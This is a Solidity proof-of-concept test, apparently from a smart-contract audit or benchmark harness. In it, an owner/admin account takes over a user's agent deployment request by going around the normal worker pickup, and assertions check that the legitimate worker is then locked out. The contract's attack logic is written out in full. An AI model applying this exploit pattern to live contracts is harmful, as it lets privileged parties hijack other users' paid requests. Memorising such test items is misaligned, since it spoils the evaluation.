// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_446_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Setup payment token
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address user = address(0xBEEF);
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Create two issued deployment requests
        bytes32 projectId1 = keccak256("project1");
        bytes32 projectId2 = keccak256("project2");
        vm.prank(user);
        bytes32 req1 = blueprint.createAgentWithToken(projectId1, "proposal1", address(0), "url", address(mockToken));
        vm.prank(user);
        bytes32 req2 = blueprint.createAgentWithToken(projectId2, "proposal2", address(0), "url", address(mockToken));

        // Register attacker (owner/admin)
        _attacker(address(this));

        // Probe before: legitimate worker picks up req1
        address worker = address(0xCAFE);
        vm.prank(worker);
        bool okBefore = _probe(
            "pickup",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, projectId1, req1)
        );
        assertTrue(okBefore, "legit pickup before failed");

        // Attack: owner/admin picks up req2 via bypass
        bytes memory data = abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, projectId2, req2);
        bool ok = _bypass("adminPickup", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Assert forbidden effect: owner is now the deploy worker
        (, address deployWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(deployWorker, address(this), "attacker not set as worker");

        // Probe after: legitimate worker tries to pick up fresh req2 -> must revert
        vm.prank(worker);
        bool okAfter = _probe(
            "pickup",
            address(blueprint),
            abi.encodeWithSelector(blueprint.submitDeploymentRequest.selector, projectId2, req2)
        );
        assertFalse(okAfter, "legit pickup after succeeded");
    }
}
